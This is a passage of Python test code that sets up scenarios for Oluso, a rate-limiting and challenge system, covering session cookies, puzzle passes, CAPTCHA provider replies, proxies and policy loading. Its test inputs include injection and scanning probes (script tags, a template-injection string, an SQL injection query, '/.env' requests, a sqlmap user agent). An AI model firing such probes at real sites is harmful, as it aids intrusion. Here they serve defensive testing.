            editor.visit("/posts/7", "POST", headers=chrome_headers(Cookie="sid=a", **JSON), body='{"a": "<script"}')
        editor.visit("/", headers=sid)
        for n in range(3):  # test strings in a URL add up either way
            editor.visit("/search", query=f"q=%7B%7B7*7%7D%7D{n}")
        editor.visit("/", headers=sid)
        saves.append(editor)
    return found + [ranking, decoy, probes, names, *dead_links, *outlast, error, shared, apart, busy, accounts, *saves]


def keys() -> List[Scene]:
    spec = {"phone": {"normalize": "digits"}, "area": {"prefix_of": "phone", "digits": 4}, "card": {},
            "code": {"normalize": "text"}}
    hashes = Scene("normalize", "How a key's value is read, and what can't be", policy(
        keys=spec, global_limits=[limit("areas", "area", 3)]), target_salt=SALT)
    for value in ("+44 7700 900123", "447700900123", "(212) 555-0100", 447700900123,
                  "\uff14\uff14\uff17\uff17\uff10\uff10",
                  "12", "", None,
                  ["447700900123"], True, "no digits"):
        hashes.decide(keys={"phone": value})
    for value in ("  Save10 ", "save10", "\uff33\uff21\uff36\uff25\uff11\uff10", 10, "x" * 3000, {"a": 1},
        "caf\u00e9", "cafe\u0301"):
        hashes.decide(keys={"code": value, "undeclared": "x"})
    listed = Scene("key_values", "The values an action accepts for a key", policy(keys=spec, actions={
        "send": {"key_values": {"area": ["44", "1212"]}}, "pay": {"key_values": {"card": ["visa", "Test Card"]}}}))
    for value in ("+447700900123", "+12125550100", "+13125550100", "882", "4", ["44"], None):
        listed.decide("/send", "POST", action="send", keys={"phone": value})
    for value in ("visa", "VISA ", "test card", "amex", {"a": 1}, ""):
        listed.decide("/pay", "POST", action="pay", keys={"card": value})
    listed.decide("/pay", "POST", action="pay")
    sessions = Scene("sessions", "Which sessions a request carries", policy(session_keys=["sid", "authorization"],
                                                                          global_limits=[limit("s", "session", 2)]))
    for cookie in ("sid=a", "sid=b; sid=a", "SID=a", "sid=", "sid=REDACTED", "; ".join(f"sid=j{i}" for i in range(12))):
        sessions.decide(headers=chrome_headers(Cookie=cookie))
    sessions.decide(headers=chrome_headers(Cookie="sid=c", Authorization="Bearer abc", sid="a"))
    starred = Scene("sessions_by_prefix", "A session key that ends in * is every cookie whose name starts with it",
                    policy(session_keys=["wp_in_*"], global_limits=[limit("s", "session", 2)]))
    for cookie in ("wp_in_1=a", "wp_in_2=a", "WP_IN_1=a", "wp_in_=a", "wp_in=a", "x_wp_in_1=a", "wp_in_*=a",
                   "wp_in_1=b; wp_in_1=c; wp_in_2=d", "wp_in_1=", "wp_in_1=REDACTED",
                   "; ".join(f"wp_in_{i % 3}=j{i}" for i in range(14)), "wp_in_1=c"):
        starred.decide(headers=chrome_headers(Cookie=cookie))
    starred.decide(headers=chrome_headers(wp_in_1="a"))
    # PHP reads a space, a dot, and a [ in a cookie's name as an underscore, and it decodes the value. The limit stops
    # the second request of each pair that names one session.
    spelled = Scene("session_spellings", "A session cookie counts under each spelling that PHP reads as the same one",
                    policy(session_keys=["wp_in_*", "my.sid"], global_limits=[limit("s", "session", 1)]))
    for pair in (("wp_in_1=ada1", "wp.in_1=ada1"), ("wp_in_1=ada2", "wp in 1=ada2"), ("wp_in_1=ada3", "wp[in_1=ada3"),
                 ("wp_in_1=ada4", "wp_in_1=%61da4"), ("wp_in_1=ada5", "wp-in_1=ada5"),
                 ("wp_in_1=ada6", "wp_in_1=%2561da6"), ("wp_in_1=a%2Fb7", "wp_in_1=a/b7"),
                 ("wp_in_1=a8%zz", "wp_in_1=%618%zz"), ("wp_in_1=a+9", "wp_in_1=a%209"),
                 ("wp_in_1=%c3%a910", "wp_in_1=\u00e910"), ("wp_in_1=%ff11", "wp_in_1=%FE11"),
                 ("wp_in_1=%FF12%4", "wp_in_1=%ff12%4"), ("my.sid=ada13", "my_sid=ada13"),
                 ("my.sid=ada14", "MY.SID=%61da14"), ("my.sid=ada15", "my.sid.1=ada15")):
        for cookie in pair:
            spelled.decide(headers=chrome_headers(Cookie=cookie))
    # The first and the last copy of a cookie always count, under each spelling, and too many names are an attack.
    padded = Scene("session_padding", "Made-up cookies beside the real one can't hide it, and more than 8 names for "
                   "one key stop the request", policy(session_keys=["wp_in_*", "my_sid"],
                                                  global_limits=[limit("s", "session", 1)]))
    for at, cookies in enumerate((
            [f"wp_in_z{i}=j{i}" for i in range(7)] + ["wp_in_1={}"],
            ["wp_in_1={}", "wp_in_1=x"] + [f"wp_in_z{i}=k{i}" for i in range(7)],
            [f"wp_in_z{i}=l{i}" for i in range(8)] + ["my_sid={}"],
            [f"my.sid=m{i}" for i in range(9)] + ["my_sid={}", "my.sid=m9"],
            [f"wp_in_z{i}=n{i}" for i in range(8)] + ["wp_in_1={}"],
            ["my_sid={}"] + [f"wp_in_z{i}=o{i}" for i in range(20)],
            [f"wp_in_z{i}=" for i in range(20)] + ["wp_in_1={}"],
            [f"wp_in_z{i % 3}=p{i}" for i in range(20)] + ["wp_in_1={}"])):
        real = next(cookie for cookie in cookies if "{}" in cookie).format(f"real{at}")
        for cookie in (real, "; ".join(cookies).format(f"real{at}")):
            padded.decide(headers=chrome_headers(Cookie=cookie))
    return [hashes, listed, sessions, starred, spelled, padded]


# Challenges

def _challenge_policy(**extra) -> dict:
    return policy(challenge={"difficulty": 8, "token_ttl": 120, "pass_ttl": 600, "max_uses": 3, **extra},
                  global_limits=[limit("soft", "ip", 1, 3600, passable=True)])


def _with_pass(name: str = "p1", **extra) -> dict:
    return chrome_headers(Cookie=f"{PASS_COOKIE}={{{{{name}}}}}", **extra)


def challenges() -> List[Scene]:
    def scene(name, about, policy_=None):
        made = Scene(name, about, policy_ or _challenge_policy(), challenge_secret=SECRET)
        made.decide()
        made.decide()  # over the soft limit: a challenge from here on
        return made

    def earn(made, token="t1", name="p1", **request):
        given = made.request(**request)
        made.add("issue", request=given, save=token)
        made.add("submit", request=given, token=f"{{{{{token}}}}}", answer={"solve": 8}, save=name)

    flow = scene("flow", "Issue, solve, and pass, until the pass runs out of uses")
    earn(flow)
    for _ in range(4):
        flow.decide(headers=_with_pass())
    # Five assets, a page, and two more assets are the pass's 3 uses, so nothing after them gets through.
    assets = scene("page_assets", "Five page assets, or part of five, are one use of a pass")
    earn(assets)
    for path in ["/a.css", "/b.js"] + [f"/{n}.png" for n in range(3)] + ["/page", "/c.png", "/d.png", "/page"] + [
            f"/{n}.jpg" for n in range(5)]:
        assets.decide(path, headers=_with_pass())
    named = scene("page_assets_on_a_route", "An asset takes a whole use of a pass on an action whose own rate limit "
                                            "counts it in full, and part of one elsewhere", policy(
        challenge={"difficulty": 8, "token_ttl": 120, "pass_ttl": 600, "max_uses": 3},
        global_limits=[limit("soft", "ip", 1, 3600, passable=True)],
        routes=[{"name": "search", "path_prefix": "/search", "action": "search"},
                {"name": "files", "path_prefix": "/files", "action": "files"},
                {"name": "labelled", "path_prefix": "/labelled"}],
        actions={"search": {"limits": [limit("search-rate", "ip", 100, 60)]},
                 "files": {"limits": [limit("missing", "ip", 100, 60, outcome="not_found")]}}))
    earn(named)
    for path in [f"/files/{n}.png" for n in range(5)] + [f"/labelled/{n}.png" for n in range(5)] + [
            f"/search/{n}.png" for n in range(2)] + ["/x.png"]:
        named.decide(path, headers=_with_pass())
    spread = scene("page_assets_distinct", "A limit that counts distinct paths of every request counts assets in "
                                           "full, so a pass does too", policy(
        challenge={"difficulty": 8, "token_ttl": 120, "pass_ttl": 600, "max_uses": 3},
        global_limits=[limit("soft", "ip", 1, 3600, passable=True)],
        routes=[{"name": "shop", "path_prefix": "/shop", "action": "shop"}],
        actions={"shop": {"limits": [limit("walk", "ip", 100, 60, distinct="path")]}}))
    earn(spread)
    for n in range(4):
        spread.decide(f"/shop/{n}.png", headers=_with_pass())
    age = scene("pass_ttl", "A pass ends after pass_ttl")
    earn(age)
    age.decide(headers=_with_pass())
    age.wait(595)
    age.decide(headers=_with_pass())
    age.wait(10)
    age.decide(headers=_with_pass())
    other = scene("another_client", "A pass opens nothing for another address or browser, or once changed")
    earn(other)
    for ip in (BOB, EVE):
        for _ in range(2):
            other.decide(ip=ip, headers=_with_pass())
    other.decide(headers={"User-Agent": "ExampleApp/1", "Cookie": f"{PASS_COOKIE}={{{{p1}}}}"})
    other.decide(headers=chrome_headers(Cookie=f"{PASS_COOKIE}={{{{p1}}}}0"))
    other.decide(headers=chrome_headers(Cookie=f"{PASS_COOKIE}=junk; {PASS_COOKIE}={{{{p1}}}}"))
    reuse = scene("one_pass_per_token", "Each token earns one pass, within its own time")
    given = reuse.request()
    earn(reuse)
    reuse.add("submit", request=given, token="{{t1}}", answer={"solve": 8})
    reuse.add("issue", request=given, save="t2")
    reuse.wait(121)
    reuse.add("submit", request=given, token="{{t2}}", answer={"solve": 8})
    reuse.add("issue", request=given, save="t3")
    reuse.add("submit", request=reuse.request(ip=BOB), token="{{t3}}", answer={"solve": 8})
    reuse.add("submit", request=reuse.request(headers={"User-Agent": "ExampleApp/1"}), token="{{t3}}",
        answer={"solve": 8})
    reuse.add("submit", request=given, token="{{t3}}", answer={"solve": 8}, save="p3")
    wrong = scene("wrong_answers", "Five wrong answers end a token")
    given = wrong.request()
    wrong.add("issue", request=given, save="t1")
    for answer in ({"wrong": 8}, "not an answer", {"wrong": 8}, None, {"wrong": 8}, 7, {"wrong": 8}, {"solve": 8}):
        wrong.add("submit", request=given, token="{{t1}}", answer=answer)
    for token in ("junk", "", 5, "v1.a.b.c.d.e.f", "{{t1}}x"):
        wrong.add("submit", request=given, token=token, answer="0")
    rising = scene("rising_difficulty", "A client that solves again and again gets harder puzzles",
                   _challenge_policy(max_uses=1))
    headers = chrome_headers()
    for n in range(1, 12):
        given = rising.request(headers=headers)
        rising.add("issue", request=given, save=f"t{n}")
        rising.add("submit", request=given, token=f"{{{{t{n}}}}}", answer={"solve": 8 + (n - 1) // 5}, save=f"p{n}")
        headers = _with_pass(f"p{n}")
    firm = Scene("firm_limit", "A limit that isn't passable takes no pass", policy(challenge={"difficulty": 8},
                 global_limits=[limit("firm", "ip", 1, 3600)]), challenge_secret=SECRET)
    firm.decide()
    earn(firm)
    firm.decide()
    firm.decide(headers=_with_pass())
    none = Scene("no_secret", "With no secret there are no challenges", _challenge_policy())
    none.add("issue", request=none.request())
    none.add("submit", request=none.request(), token="junk", answer="1")
    return [flow, assets, named, spread, age, other, reuse, wrong, rising, firm, none]


def python_tokens() -> List[Scene]:
    """Tokens and passes that Python issued. JavaScript must take the good ones, and refuse the rest."""
    config = load_policy(_challenge_policy()).challenge
    count = [0]

    def fixed(size):
        count[0] += 1
        return f"{count[0]:0{size * 2}x}"

    def issue(ip=ALICE, at=NOW, site="*", secret=SECRET, conf=config):
        issuer = Challenges(secret.encode(), MemoryStore(), lambda: at)
        req = Request.build("GET", HOST, "/", chrome_headers(), ip=ip)
        with mock.patch("oluso.challenge.secrets.token_hex", fixed):
            token = issuer.issue(req, site, conf)["token"]
            answer = solve(token, 8)
            return token, answer, issuer.solve(req, site, conf, token, answer)

    token, answer, cookie = issue()
    parts, pieces = token.split("."), cookie.split(".")
    v6_token, v6_answer, v6_cookie = issue(ip="2001:db8::1")

    def changed(items, index, value):
        return ".".join(value if i == index else p for i, p in enumerate(items))

    good = Scene("token", "A token that Python issued earns a pass, once, and the pass works", _challenge_policy(),
                 challenge_secret=SECRET)
    given = good.request()
    good.decide()
    good.decide()
    good.add("submit", request=given, token=token, answer=almost(token, 8))
    good.add("submit", request=given, token=token, answer=answer, save="p1")
    good.add("submit", request=given, token=token, answer=answer)
    good.decide(headers=_with_pass())
    six = "2001:db8::ffff"  # the same /64 as the address the token went to
    good.add("submit", request=good.request(ip=six), token=v6_token, answer=v6_answer, save="p2")

    bad = Scene("token_refused", "Tokens from Python that must be refused: changed, expired, or another client's",
                _challenge_policy(), challenge_secret=SECRET)
    for forged in (changed(parts, 0, "v2"), changed(parts, 2, str(NOW + 1)), changed(parts, 3, "1"),
                   changed(parts, 4, "0" * 16), changed(parts, 5, "f" * 16), changed(parts, 6, "0" * 32),
                   token.upper(), token + ".", ".".join(parts[:6]), " " + token, token + "\n"):
        bad.add("submit", request=given, token=forged, answer=solve(forged, 8))
    bad.add("submit", request=bad.request(ip=BOB), token=token, answer=answer)
    bad.add("submit", request=bad.request(headers={"User-Agent": "ExampleApp/1"}), token=token, answer=answer)
    for options in ({"secret": "another secret of 32 characters."}, {"site": "app.example.com"}, {"at": NOW + 500}):
        foreign, right, _ = issue(**options)
        bad.add("submit", request=given, token=foreign, answer=right)
    bad.at = NOW + 120
    bad.add("submit", request=given, token=token, answer=answer, save="p1")  # the last second it's good
    late, late_answer, _ = issue()
    bad.add("submit", request=given, token=late, answer=late_answer)

    passes = Scene("pass", "Passes that Python issued: the good one works until its uses run out", _challenge_policy(),
                   challenge_secret=SECRET)
    passes.decide()
    passes.decide()

    def carry(value, **request):
        passes.decide(**{"headers": chrome_headers(Cookie=f"{PASS_COOKIE}={value}"), **request})
    for forged in (changed(pieces, 0, "v2"), changed(pieces, 2, str(NOW + 1)), changed(pieces, 3, "0" * 16),
                   changed(pieces, 4, "f" * 16), changed(pieces, 5, "0" * 32), cookie.upper(), token,
                   issue(secret="another secret of 32 characters.")[2], issue(site="app.example.com")[2],
                   issue(at=NOW + 500)[2]):
        carry(forged)
    for _ in range(4):
        carry(cookie)
    for _ in range(2):
        carry(cookie, ip=BOB)
    for _ in range(2):
        carry(v6_cookie, ip=six)
    old = issue()[2]
    passes.at = NOW + 600
    carry(old)
    carry(old)
    # A pass names its run, so the puzzles of one that keeps solving on Python and JavaScript alike keep rising.
    passes.add("issue", request=passes.request(headers=chrome_headers(Cookie=f"{PASS_COOKIE}={old}")), save="t1")
    return [good, bad, passes]


SITE_KEYS = {"turnstile": "0x4AAAAAAATestSiteKey", "hcaptcha": "10000000-aaaa-bbbb-cccc-000000000001",
             "recaptcha_v2": "6LtestSiteKeyForVersionTwo", "recaptcha_v3": "6LtestSiteKeyForVersionThree"}
PROVIDER_SECRET = "a test provider secret"


def provider_scenes() -> List[Scene]:
    found = []

    def scene(name, about, provider, options=None, secret=PROVIDER_SECRET, **challenge):
        made = Scene(f"{provider}_{name}", about, _challenge_policy(provider={
            "name": provider, "site_key": SITE_KEYS[provider], "hosts": [HOST, "*.shop.example.com"],
            **(options or {})},
            **challenge), challenge_secret=SECRET, provider_secrets={provider: secret})
        made.decide()
        made.decide()
        found.append(made)
        return made

    count = [0]

    def ask(made, reply, status=200, provider_token=None, token=None, save=None, **request):
        """One token, and one answer from the provider about it."""
        count[0] += 1
        name = f"t{count[0]}"
        given = made.request(**request)
        if token is None:
            made.add("issue", request=given, save=name)
        if isinstance(reply, dict):
            reply = {k: v.replace("{{cdata}}", f"{{{{{name}.cdata}}}}") if isinstance(v, str) else v for k,
                v in reply.items()}
            reply = json.dumps(reply)
        made.add("submit", request=given, token=token or f"{{{{{name}}}}}",
                 provider_token=f"provider-token-{count[0]}" if provider_token is None else provider_token,
                 reply=reply if reply == "unreachable" else {"status": status, "body": reply}, save=save)
        return name

    for provider in SITE_KEYS:
        extra = {"turnstile": {"action": "oluso", "cdata": "{{cdata}}"},
                 "recaptcha_v3": {"action": "oluso", "score": 0.9}}.get(provider, {})
        good = {"success": True, "hostname": HOST, **extra}
        flow = scene("flow", f"A person passes {provider}, and the pass works", provider)
        name = ask(flow, good, save="p1")
        flow.decide(headers=_with_pass())
        ask(flow, good, token=f"{{{{{name}}}}}")  # the token has earned its pass
        flow.add("submit", request=flow.request(), token=f"{{{{{name}}}}}", answer={"solve": 8})  # no puzzle here
        refused = scene("refused", f"Answers from {provider} that earn nothing", provider,
                        {"max_checks_per_client_minute": 1000})
        for reply in ({**good, "success": False, "error-codes": ["invalid-input-response"]}, {**good,
            "success": "true"},
                      {**good, "success": 1}, {**good, "hostname": "evil.example.net"}, {**good, "hostname": ""},
                      {**good, "hostname": None}, {**good, "hostname": "not-provided"}, {**good, "action": "other"},
                      {**good, "cdata": "0" * 32}, {**good, "score": 0.1}, {**good, "score": True}, {**good,
                      "score": "0.9"},
                      "[]", "not json", "", "unreachable"):
            ask(refused, reply)
        for status in (302, 400, 500):
            ask(refused, good, status=status)
        ask(refused, {**good, "hostname": "EU.shop.example.com."}, save="p1")
        for junk in ("", "a b", "caf\u00e9", "x" * 9000):
            ask(refused, good, provider_token=junk)
        sent = scene("send_ip", f"What Oluso sends {provider} with send_ip, and with text to escape", provider, {
            "send_ip": True})
        ask(sent, good, provider_token="a+b&c=d/e%20~!'()*")
        ask(sent, good, ip="2001:db8::1")
        ask(sent, good, ip="")

    reused = scene("reused_token", "A provider's token is taken once, and calls are capped", "hcaptcha", {
        "max_checks_per_client_minute": 3})
    good = {"success": True, "hostname": HOST}
    for token in ("same", "same", "b", "c", "d"):
        ask(reused, good, provider_token=token)
    reused.wait(60)
    ask(reused, good, provider_token="e")
    puzzle = scene("allow_puzzle", "With allow_puzzle the puzzle works beside the provider", "turnstile", {
        "allow_puzzle": True, "size": "compact"})
    puzzle.add("issue", request=puzzle.request(), save="t0")
    puzzle.add("submit", request=puzzle.request(), token="{{t0}}", answer={"solve": 8}, save="p0")
    puzzle.decide(headers=_with_pass("p0"))
    score = scene("min_score", "A score just under and at the policy's floor", "recaptcha_v3", {"min_score": 0.7})
    for value in (0.69, 0.7, 1):
        ask(score, {"success": True, "hostname": HOST, "action": "oluso", "score": value})
    test_keys = scene("test_keys", "A published test secret, which answers for no real host", "turnstile", {
        "test_keys": True}, secret="1x0000000000000000000000000000000AA")
    ask(test_keys, {"success": True, "hostname": "example.com"}, provider_token="XXXX.DUMMY.TOKEN.XXXX")
    ask(test_keys, {"success": True, "hostname": "example.com"}, provider_token="XXXX.DUMMY.TOKEN.XXXX")
    return found


# The Runtime

def runtime() -> List[Scene]:
    found = []

    def scene(name, about, policy_=None, rulepack=None, **settings):
        made = Scene(name, about,
            engines=[{"policy": policy_ or policy(), **({"rulepack": rulepack} if rulepack else {}),
                                            "settings": settings}], event=False)
        found.append(made)
        return made

    def handle(made, path="/", method="GET", remote="192.0.2.1", headers=None, query="", save=None, **extra):
        call = {"method": method, "host": HOST, "path": path, "query": query, "remote": remote,
                "headers": [[k, v] for k, v in (headers if isinstance(headers, list) else
                                                {**chrome_headers(), **(headers or {})}.items())]}
        for key in ("body", "body_complete", "scheme", "named_client", "edge_headers", "fragment"):
            if key in extra:
                call.setdefault("options", {})[key] = extra.pop(key)
        return made.add("handle", call=call, save=save, **extra)

    forwarded = (None, "", "198.51.100.7", "10.9.9.9, 198.51.100.7", "198.51.100.7, 192.0.2.2", "192.0.2.3, 192.0.2.2",
                 "junk, 198.51.100.7", "198.51.100.7, junk", "198.51.100.7:4000", "2001:db8::7", " 198.51.100.7 ",
                 "::ffff:198.51.100.7")
    client = scene("client_ip", "The client's address, behind a proxy that is ours and one that isn't",
                   TRUSTED_PROXIES=["192.0.2.0/24", "2001:db8:f::/48"])
    for remote in ("192.0.2.1", "203.0.113.1", "2001:db8:f::1", "", "/run/app.sock"):
        for value in forwarded:
            handle(client, remote=remote, headers={} if value is None else {"X-Forwarded-For": value})
    handle(client, headers=[["User-Agent", "a"], ["X-Forwarded-For", "198.51.100.1"], ["X-Forwarded-For",
        "198.51.100.2"]],
           headers_read=True)
    socket = scene("socket_peer", "A proxy on the same host, over a socket", TRUST_SOCKET_PEER=True)
    for remote in ("", "/run/app.sock", "203.0.113.1"):
        handle(socket, remote=remote, headers={"X-Forwarded-For": "198.51.100.7"})
    edge = scene("edge_headers", "Country, ASN, and scheme count only from our own proxy",
        TRUSTED_PROXIES=["192.0.2.1/32"],
                 CLIENT_IP_HEADER="CF-Connecting-IP", COUNTRY_HEADER="HTTP_CF_IPCOUNTRY", ASN_HEADER="X-ASN")
    for remote in ("192.0.2.1", "203.0.113.1"):
        for country, asn, scheme in (("DE", "64500", "https"), ("A-LONG-COUNTRY", "AS64500", "HTTP, https"), ("",
            " 7 ", "ftp")):
            handle(edge, remote=remote, scheme="http", headers={
                "CF-Connecting-IP": "198.51.100.7", "X-Forwarded-For": "198.51.100.8", "CF-IPCountry": country,
                "X-ASN": asn, "X-Forwarded-Proto": scheme})
    handle(edge, remote="198.51.100.9", named_client=True, headers={"CF-IPCountry": "DE", "X-ASN": "64500"})
    handle(edge, remote="198.51.100.9", named_client=True, edge_headers=True, headers={"CF-IPCountry": "DE",
        "X-ASN": "64500"})

    fields = scene("target_and_keys", "The account and the keys that a request names", policy(
        keys={"card": {}, "phone": {"normalize": "digits"}, "api_key": {}}, global_limits=[limit("t", "target", 2)]),
        KEY_FIELDS={"card": ["card", "card_id"], "phone": ["phone"], "undeclared": ["x"]},
        KEY_HEADERS={"api_key": "X-API-Key"}, TARGET_SALT=SALT)
    boundary = {"Content-Type": 'multipart/form-data; boundary="B"'}
    for headers, body in ((JSON, '{"username": "alice", "card": 5, "phone": "+44 7700 900123"}'),
                          (JSON, '{"username": "  ", "email": "a@example.com", "card": " ", "card_id": "c9"}'),
                          (JSON, '{"username": 5, "phone": true}'), (JSON, "[1]"), (JSON, '{"username": "a'),
                          (FORM, "username=alice&username=bob&card=&card_id=c1"), (FORM, "email=a%2Bb%40example.com"),
                          (boundary,
                          '--B\r\nContent-Disposition: form-data; name="username"\r\n\r\ncarol\r\n--B--\r\n'),
                          ({"Content-Type": "text/plain"}, "username=alice"),
                          ({"Content-Type": "APPLICATION/JSON; charset=utf-8", "X-API-Key": "k1"},
                          '{"email": "a@example.com"}')):
        handle(fields, "/login", "POST", headers=headers, body=body)

    outcomes = scene("outcomes", "Outcomes from the app's response, and ones the policy doesn't declare", policy(
        outcomes={"declined": "failure"}, keys={"card": {}}, global_limits=[limit("d", "ip", 2, outcome="declined")]))
    for outcome, card in (("declined", "c1"), ("made-up", None), ("declined", None), (None, None)):
        of = handle(outcomes, "/pay", "POST")
        outcomes.add("record", of=of, status=200, outcome=outcome, keys={"card": card} if card else None)
    for headers in ([["X-Oluso-Outcome", " Declined "], ["Content-Type", "text/plain"]],
        [["x-oluso-outcome", "failure"]],
                    [["Content-Type", "text/plain"]]):
        outcomes.add("take_outcome", headers=headers)

    answers = scene("answers", "What a stopped request gets: a puzzle, a plain 429, or a 403", policy(
        challenge={"difficulty": 8, "pass_ttl": 600, "max_uses": 2},
        global_limits=[limit("soft", "ip", 1, passable=True)],
        actions={"hold": {"limits": [limit("held", "ip", 1, verdict="hold")]},
            "firm": {"limits": [limit("firm", "ip", 1)]}}),
        CHALLENGE_SECRET=SECRET, RETRY_AFTER=77)
    handle(answers)
    handle(answers, save="t1")
    handle(answers, headers={"Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document"})
    handle(answers, headers=[["User-Agent", "ExampleApp/1"], ["Accept", "text/html"]])
    path = "/.oluso/challenge"
    given = {"headers": JSON, "scheme": "https"}
    handle(answers, path, "POST", body='{"token": "{{t1}}", "answer": {"wrong": 8}}', save="t2", **given)
    handle(answers, path, "POST", body='{"token": "{{t1}}", "answer": {"solve": 8}}', save="p1", **given)
    for _ in range(3):
        handle(answers, headers={"Cookie": f"{PASS_COOKIE}={{{{p1}}}}"})
    handle(answers, path, save="t3")
    handle(answers, "/.OLUSO//challenge/", prefix="/app")
    handle(answers, path, "PUT")
    handle(answers, path, "POST", headers=JSON, body="{}")
    handle(answers, path, "POST", headers=JSON, body="")
    for action in ("hold", "hold", "firm", "firm"):
        handle(answers, remote="203.0.113.5", action=action)
    handle(answers, "/.env", remote="203.0.113.6", query="id=1%27+OR+1=1--")

    secure = scene("provider_answers", "The endpoint with a provider: what a client gets, and what it sends back",
        policy(
        challenge={"provider": {"name": "turnstile", "site_key": SITE_KEYS["turnstile"], "hosts": [HOST]}},
        global_limits=[limit("soft", "ip", 1, passable=True)]), CHALLENGE_SECRET=SECRET,
        PROVIDER_SECRETS={"turnstile": PROVIDER_SECRET})
    handle(secure)
    handle(secure, save="t1")
    handle(secure, path, "POST", headers=JSON, body='{"token": "{{t1}}", "provider_token": "pt-1"}', save="p1", reply={
        "status": 200,
        "body": '{"success": true, "hostname": "app.example.com", "action": "oluso", "cdata": "{{t1.cdata}}"}'})
    handle(secure, headers={"Cookie": f"{PASS_COOKIE}={{{{p1}}}}"})

    down = scene("fail_open", "A store that fails lets requests through, unless what they carry earns a block, and "
                 "rests Oluso once it keeps failing", policy(global_limits=[limit("rate", "ip", 1)]))
    tool = {"User-Agent": "sqlmap/1.8"}
    of = handle(down)
    handle(down, "/.env", store_down=True)
    handle(down, "/.env", headers=tool, store_down=True)
    down.add("record", of=of, status=404, store_down=True)
    handle(down, store_down=True)
    handle(down, store_down=True)
    for _ in range(6):  # resting, though the store is back
        handle(down, "/.env")
    handle(down, "/.env", headers=tool)  # judged alone while resting
    down.wait(20)
    handle(down, store_down=True)
    down.wait(20)
    handle(down, store_down=True)
    handle(down, "/.env")
    return found


def swaps() -> List[Scene]:
    swap = Scene("swap", "A new policy or rule pack takes over, and the counters stay", policy(
        global_limits=[limit("rate", "ip", 2)]))
    swap.decide()
    swap.decide()
    swap.add("swap", policy=policy(version="test-2", global_limits=[limit("rate", "ip", 5)]))
    swap.decide()
    swap.add("swap", rulepack=pack(rule("test/all", {"field": "path", "op": "prefix", "value": "/"})))
    swap.decide()
    swap.add("swap", policy=policy(version="test-3", global_limits=[limit("rate", "ip", 1)]))
    swap.decide()
    return [swap]


def loading() -> List[dict]:
    """Policies and rule packs, and whether Python accepts them."""
    bad_limits = [limit("a|b", "ip", 1), limit("a", "nobody", 1), limit("a", "ip", 0), limit("a", "ip", 1, 0),
                  limit("a", "ip", 1, verdict="allow"), limit("a", "ip", 1, outcome="nothing"), limit("a", "ip", 1,
                      distinct="ip"),
                  limit("a", "ip", 1, distinct="junk"), limit("a", "ip_objects", 1, distinct="path"), limit("a", "ip",
                      1, typo=1),
                  limit("a", "ip", 1, surge_factor=2), limit("a", "all", 1, surge_factor=0.5, spare={"within": 60}),
                  limit("a", "all", 1, surge_factor=2, baseline_windows=1, spare={"within": 60}), limit("a", "ip", 1,
                      min_failure_ratio=0.5),
                  limit("a", "ip", 1, outcome="failure", min_failure_ratio=1.5), limit("a", "ip", 1, passable=True,
                      verdict="block"),
                  limit("a", "ip", 1, confirmed_by="nothing"), limit("a", "ip", 1, min_unconfirmed_ratio=0.5),
                  limit("a", "ip", 1, min_distinct=2), limit("a", "ip", 1, distinct="path", min_distinct=1),
                  limit("a", "ip", 1, spare={"min_trust": 3}), limit("a", "all", 1, spare={}), limit("a", "ip", 1,
                      flag_ttl=-1),
                  limit("a", "ip", 1, flag_ttl="1h"), limit("a", "ip", "5"), limit("a", "ip", 1, passable="yes"),
                  *[limit("a", "ip", 1, assets_as_one=each) for each in (0, 1, True, "5", 2.5, None)],
                  limit("a", "ip", 1, assets_as_one=5, outcome="failure"), limit("a", "ip", 1, assets_as_one=5,
                      distinct="path"), limit("a", "ip_objects", 1, assets_as_one=5),
                  limit("a", "all", 1, assets_as_one=5, surge_factor=2, spare={"within": 60}),
                  *[limit("a", "ip", 1, people_only=each) for each in ("yes", 1, None)]]
    good_limits = [limit("a", "ip", 1), limit("a", "all", 1, spare={"within": 60}), limit("a", "ip", 1,
        distinct="path", min_distinct=2), limit("a", "ip", 1, assets_as_one=5), limit("a", "ip", 1, people_only=True),
        limit("a", "ip", 1, people_only=False)]
    provider = {"name": "turnstile", "site_key": "0x4", "hosts": [HOST]}
    policies = [policy(global_limits=[item]) for item in bad_limits + good_limits] + [
        {}, {"version": ""}, {"version": 1}, {"version": "a"}, policy(mode="on"), policy(typo=1),
        policy(trusted_networks=["junk"]),
        policy(trusted_networks=["192.0.2.7/24"]), policy(address_flag_verdict="allow"), policy(probe_flag_ttl=-1),
        policy(probe_limit=-1), policy(routes=[{"name": "a"}]), policy(routes=[{"path_prefix": "/"}]),
        policy(routes=[{"name": "a", "path_prefix": "x"}]),
        policy(routes=[{"name": "a", "path_prefix": "/", "kind": "robot"}]),
        policy(routes=[{"name": "a", "path_prefix": "/", "allow_networks": ["192.0.2.0/24"]}]),
        policy(routes=[{"name": "a", "path_prefix": "/", "decoy": True, "kind": "machine"}]),
        policy(routes=[{"name": "a", "path_prefix": "/a", "action": "nothing"}]),
        policy(routes=[{"name": "a", "path_prefix": "/{b"}]),
        *(policy(routes=[{"name": "a", "path_ends": value}]) for value in (
            ["login", "/session", "oauth/token"], ["Log In.php/"], [], "login", None, {}, [""], ["/"], ["//"], ["."],
            ["a/.."], [5], [None], [["login"]], ["log*"], ["{id}/login"], ["login?a"], ["login#a"], ["it's"], [True],
            ["login/*"], ["/session/*", "a/b/*"], ["Log In.php/*"], ["/*"], ["*"], ["//*"], ["login/*/x"], ["login/**"],
            ["login/*/*"], ["login*"], ["./*"], ["login//*"])),
        *(policy(routes=[{"name": "a", "path_ends": ["token"], "fields": value}]) for value in (
            ["password"], ["Pass_Word", "p\u00a0w"], [], "password", None, {}, [""], ["_- "], [5], [None],
            ["password", "\u2003"])),
        *(policy(routes=[{"name": "a", "path_prefix": "/a", "cookies": value}]) for value in (
            ["sid"], ["Signed_In_*", "sid"], [], "sid", None, {}, [""], [5], [None], ["sid", ""], ["*"], ["a*b"],
            ["a**"], ["*_id"])),
        *(policy(routes=[{"name": "a", "path_ends": ["token"], "unread": value}]) for value in (
            True, False, "yes", 1, None)),
        *(policy(routes=[{"name": "a", "path_prefix": "/token", "unread": value}]) for value in (True, False)),
        policy(routes=[{"name": "a", "path_ends": ["token"], "unread": True, "fields": ["password"]}]),
        policy(routes=[{"name": "a", "path_prefix": "/token", "fields": ["password"]}]),
        policy(routes=[{"name": "a", "path_prefix": "/token", "fields": []}]),
        policy(routes=[{"name": "a", "path_prefix": "/", "hosts": ["*"]}]),
        policy(routes=[{"name": "a", "path_prefix": "/", "hosts": []}]),
